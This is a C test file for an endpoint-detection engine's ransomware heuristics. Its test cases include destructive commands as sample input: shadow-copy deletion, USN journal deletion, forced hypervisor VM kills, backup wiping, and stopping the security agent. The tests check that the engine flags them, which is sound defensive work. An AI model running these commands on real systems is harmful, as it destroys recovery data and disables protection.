static void test_ransom_p0_hardening_heuristics(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;

  /* 1. Safe Mode, VSS resize, diskshadow, and fsutil USN delete trigger recovery tamper. */
  const struct {
    const char *proc;
    const char *cmd;
  } recovery_cases[] = {
      {"bcdedit.exe", "bcdedit.exe /set {default} safeboot network"},
      {"vssadmin.exe", "vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=401MB"},
      {"diskshadow.exe", "diskshadow.exe /s C:\\temp\\del.txt"},
      {"fsutil.exe", "fsutil.exe usn deletejournal /d C:"},
  };
  for (size_t i = 0; i < sizeof(recovery_cases) / sizeof(recovery_cases[0]); ++i) {
    init(&r);
    snprintf(r.process_name, sizeof(r.process_name), "%s", recovery_cases[i].proc);
    snprintf(r.cmdline, sizeof(r.cmdline), "%s", recovery_cases[i].cmd);
    edr_detection_decision_evaluate(&r, &d);
    assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":true") != NULL);
    cJSON *root = parse_context(&r);
    cJSON *signals = context_object(root, "signals", NULL);
    cJSON *chain_score = cJSON_GetObjectItemCaseSensitive(signals, "ransom_chain_score");
    assert(cJSON_IsNumber(chain_score) && chain_score->valueint >= 40);
    cJSON_Delete(root);
  }

  /* 2. Single-target termination/stop of our own agent triggers security_product_kill. */
  const struct {
    const char *proc;
    const char *cmd;
    int expect_kill;
  } self_cases[] = {
      {"sc.exe", "sc.exe stop FDSecurityAgent", 1},
      {"taskkill.exe", "taskkill.exe /F /IM FDSensor.exe", 1},
      {"taskkill.exe", "taskkill.exe /F /IM notepad.exe", 0},
      {"powershell.exe", "powershell.exe -NoProfile -File C:\\Program Files\\FDSecurity\\FDSensorTaskLaunch.ps1", 0},
      {"taskkill.exe", "taskkill.exe /F /IM FDSensorHelper.exe", 0},
  };
  for (size_t i = 0; i < sizeof(self_cases) / sizeof(self_cases[0]); ++i) {
    init(&r);
    snprintf(r.process_name, sizeof(r.process_name), "%s", self_cases[i].proc);
    snprintf(r.cmdline, sizeof(r.cmdline), "%s", self_cases[i].cmd);
    edr_detection_decision_evaluate(&r, &d);
    const char *needle = self_cases[i].expect_kill
        ? "\"security_product_kill\":true"
        : "\"security_product_kill\":false";
    assert(strstr(r.detection_context, needle) != NULL);
  }

  /* 3. Event 7045/4697 BYOVD known driver and staging-path kernel driver detection. */
  init(&r);
  r.type = EDR_EVENT_SERVICE_CREATE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "RwDrvSvc");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Windows\\Temp\\rwdrv.sys");
  snprintf(r.operation_evidence, sizeof(r.operation_evidence), "%s", "prov=sys service_type=kernel");
  edr_detection_decision_evaluate(&r, &d);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(d.confidence >= 0.86f);
  assert(strstr(d.reason, "byovd_vulnerable_driver_service") != NULL);

  init(&r);
  r.type = EDR_EVENT_SERVICE_CREATE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "CustomDrv");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Users\\Public\\custom_drv.sys");
  snprintf(r.operation_evidence, sizeof(r.operation_evidence), "%s", "prov=sec service_type=0x1");
  edr_detection_decision_evaluate(&r, &d);
  assert(strcmp(d.selection_action, "emit_alert") == 0);
  assert(strstr(d.reason, "byovd_vulnerable_driver_service") != NULL);

  init(&r);
  r.type = EDR_EVENT_SERVICE_CREATE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "Tcpip");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Windows\\System32\\drivers\\tcpip.sys");
  snprintf(r.operation_evidence, sizeof(r.operation_evidence), "%s", "prov=sys service_type=kernel");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "byovd_vulnerable_driver_service") == NULL);

  init(&r);
  r.type = EDR_EVENT_SERVICE_CREATE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "MyAppSvc");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Users\\Public\\my_app.exe");
  snprintf(r.operation_evidence, sizeof(r.operation_evidence), "%s", "prov=sec service_type=0x10");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "byovd_vulnerable_driver_service") == NULL);
}

static void test_ransom_p1_precursor_and_hypervisor_heuristics(void) {
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  cJSON *root, *signals, *chain_score;

  /* 1. BYOVD Event 7045 feeds ransom_chain_score >= 35 and triggers auto-PMFE. */
  init(&r);
  r.type = EDR_EVENT_SERVICE_CREATE;
  snprintf(r.process_name, sizeof(r.process_name), "%s", "RwDrvSvc");
  snprintf(r.file_path, sizeof(r.file_path), "%s", "C:\\Windows\\Temp\\rwdrv.sys");
  snprintf(r.operation_evidence, sizeof(r.operation_evidence), "%s", "prov=sys service_type=kernel");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.trigger_pmfe_scan == 1u);
  assert(strstr(d.trigger_reason, "ransom_precursor_tamper_pmfe") != NULL);
  root = parse_context(&r);
  signals = context_object(root, "signals", NULL);
  chain_score = cJSON_GetObjectItemCaseSensitive(signals, "ransom_chain_score");
  assert(cJSON_IsNumber(chain_score) && chain_score->valueint >= 35);
  cJSON_Delete(root);

  /* 2. WFP 5447 tamper feeds ransom_chain_score >= 35 and triggers auto-PMFE. */
  init(&r);
  r.type = EDR_EVENT_FIREWALL_RULE_CHANGE;
  snprintf(r.script_snippet, sizeof(r.script_snippet), "%s",
           "source=eventlog_wfp_5447 event_id=5447 action=delete");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.trigger_pmfe_scan == 1u);
  assert(strstr(d.trigger_reason, "ransom_precursor_tamper_pmfe") != NULL);
  root = parse_context(&r);
  signals = context_object(root, "signals", NULL);
  chain_score = cJSON_GetObjectItemCaseSensitive(signals, "ransom_chain_score");
  assert(cJSON_IsNumber(chain_score) && chain_score->valueint >= 35);
  cJSON_Delete(root);

  /* 3. Linux/Hypervisor VM kill and backup wipe trigger recovery tamper. */
  const struct {
    const char *proc;
    const char *cmd;
    int expect_tamper;
  } hv_cases[] = {
      {"esxcli", "esxcli vm process kill --type=force --world-id=1234", 1},
      {"vim-cmd", "vim-cmd vmsvc/power.off 12", 1},
      {"virsh", "virsh destroy prod-db", 1},
      {"qm", "qm stop 101", 1},
      {"restic", "restic forget --keep-last 1 --prune", 1},
      {"rm", "rm -rf /var/backups/db", 1},
      {"virsh", "virsh list --all", 0},
      {"rm", "rm -rf /tmp/build-cache", 0},
  };
  for (size_t i = 0; i < sizeof(hv_cases) / sizeof(hv_cases[0]); ++i) {
    init(&r);
    snprintf(r.process_name, sizeof(r.process_name), "%s", hv_cases[i].proc);
    snprintf(r.cmdline, sizeof(r.cmdline), "%s", hv_cases[i].cmd);
    edr_detection_decision_evaluate(&r, &d);
    if (hv_cases[i].expect_tamper) {
      assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":true") != NULL);
      root = parse_context(&r);
      signals = context_object(root, "signals", NULL);
      chain_score = cJSON_GetObjectItemCaseSensitive(signals, "ransom_chain_score");
      assert(cJSON_IsNumber(chain_score) && chain_score->valueint >= 40);
      cJSON_Delete(root);
    } else {
      assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":false") != NULL);
    }
  }

  /* 4. GPO/SYSVOL staging write triggers persistence_change. */
  init(&r);
  r.type = EDR_EVENT_FILE_WRITE;
  snprintf(r.file_path, sizeof(r.file_path), "%s",
           "C:\\Windows\\SYSVOL\\domain\\Policies\\{31B2F340}\\Machine\\Preferences\\ScheduledTasks\\ScheduledTasks.xml");
  edr_detection_decision_evaluate(&r, &d);
  assert(d.persistence_change == 1u);
}

static void init_default_ransom_policy(EdrConfig *cfg) {
  memset(cfg, 0, sizeof(*cfg));
  cfg->policy_v2.ransomware_behavior = true;
  cfg->policy_v2.ransomware_mass_write = true;
  cfg->policy_v2.ransomware_vss = true;
  cfg->policy_v2.ransomware_spread = true;
  cfg->policy_v2.ransomware_honey = true;
  cfg->policy_v2.ransomware_forensic = true;
}

static void test_ransom_policy_v2_gating(void) {
  EdrConfig cfg;
  EdrBehaviorRecord r;
  EdrDetectionDecision d;
  EdrDetectionTrigger p;

  init_default_ransom_policy(&cfg);

  /* Disable vss: recovery tamper indicator must not fire ransomware tamper scoring. */
  cfg.policy_v2.ransomware_vss = false;
  edr_policy_v2_configure(&cfg);
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "vssadmin.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "vssadmin delete shadows /all /quiet");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":false") != NULL);

  cfg.policy_v2.ransomware_vss = true;
  edr_policy_v2_configure(&cfg);
  init(&r);
  snprintf(r.process_name, sizeof(r.process_name), "vssadmin.exe");
  snprintf(r.cmdline, sizeof(r.cmdline), "vssadmin delete shadows /all /quiet");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(r.detection_context, "\"ransom_recovery_tamper\":true") != NULL);

  /* Disable spread: remote SMB ransomware scoring must be suppressed. */
  cfg.policy_v2.ransomware_spread = false;
  edr_policy_v2_configure(&cfg);
  init(&r);
  r.type = EDR_EVENT_FILE_WRITE;
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "remote_smb_ransom=1 ransomware_kind=REMOTE_SMB_ENCRYPTION smb_remote_ip=10.20.30.40");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "remote_smb_ransomware_encryption") == NULL);

  cfg.policy_v2.ransomware_spread = true;
  edr_policy_v2_configure(&cfg);
  init(&r);
  r.type = EDR_EVENT_FILE_WRITE;
  snprintf(r.script_snippet, sizeof(r.script_snippet),
           "remote_smb_ransom=1 ransomware_kind=REMOTE_SMB_ENCRYPTION smb_remote_ip=10.20.30.40");
  edr_detection_decision_evaluate(&r, &d);
  assert(strstr(d.reason, "remote_smb_ransomware_encryption") != NULL);

  /* Disable forensic: auto-PMFE precursor trigger must be suppressed. */
  cfg.policy_v2.ransomware_forensic = false;
  edr_policy_v2_configure(&cfg);
  edr_detection_trigger_evaluate(&r, &d, &p);
  assert(strstr(p.reason, "ransom_precursor_tamper_pmfe") == NULL);

  cfg.policy_v2.ransomware_forensic = true;
  edr_policy_v2_configure(&cfg);
  edr_detection_trigger_evaluate(&r, &d, &p);
  assert(p.pmfe_scan == 1u);
  assert(strstr(p.reason, "ransom_precursor_tamper_pmfe") != NULL);

  /* Restore defaults for subsequent tests. */
  init_default_ransom_policy(&cfg);
  edr_policy_v2_configure(&cfg);
}

int main(void) {
  test_ransom_p0_hardening_heuristics();
  test_ransom_p1_precursor_and_hypervisor_heuristics();
  test_ransom_policy_v2_gating();
  test_missing_write_target_never_inherits_writer();
  test_script_whitespace_padding_evasion_scoring();
  test_wfp_5447_tamper_and_semipublic_pmfe_signals();
  test_priority_is_not_detection_evidence();
  test_connection_scope_and_loopback_alert();
  test_regsvr32_remote_combo_high();
  test_regsvr32_without_combo_suppressed();
  test_management_tool_in_enterprise_path_downgrades();
  test_shellcode_recommends_minidump_and_pmfe();
  test_webshell_triggers_targeted_pmfe();
  test_pmfe_result_keeps_memory_evidence();
  test_pmfe_clean_shellcode_followup_closes_without_alert();
  test_pmfe_failed_shellcode_followup_reports_context();
  test_pmfe_suspicious_shellcode_followup_keeps_alert();
  test_rmm_enterprise_allowlist_policy_suppresses_remote_noise();
  test_process_context_window_correlates_remote_script();
  test_pid_only_parent_context_does_not_cross_generations();
  test_file_policy_allowlist_suppresses_known_rmm();
  test_false_positive_feedback_policy_suppresses_known_tool();
  test_event_quality_high_signal_emits_alert();
  test_event_quality_fp_feedback_downgrades();
  test_event_quality_detected_shellcode_alert();
  test_event_quality_suppressed_p0_retains_score();
  test_conditional_suppression_downgrades_matching_variant();
  test_conditional_suppression_skips_high_signal();
  test_conditional_suppression_preserves_scope_and_counterexamples();
  test_conditional_suppression_requires_complete_counterexample_text();
  test_powershell_passthru_not_webshell_and_php_kept();
  test_builtin_powershell_manifest_persistence_and_versioned_suppression();
  test_conditional_suppression_helper_matches_and_guards();
  test_ransom_recovery_requires_dangerous_args();
  test_ransom_single_counter_does_not_emit_burst();
  test_ransom_recovery_plus_file_burst_still_alerts();
  test_ransom_control_threshold_context();
  test_detection_context_preserves_long_fields_below_total_limit();
  test_detection_context_preserves_multibyte_field();
  test_detection_context_escape_round_trip();
  test_detection_context_invalid_utf8_is_explicitly_omitted();
  test_detection_context_worst_case_record_omits_whole_fields();
  test_detection_context_allocation_failure_is_explicit();
  puts("detection_decision ok");
  return 0;
}
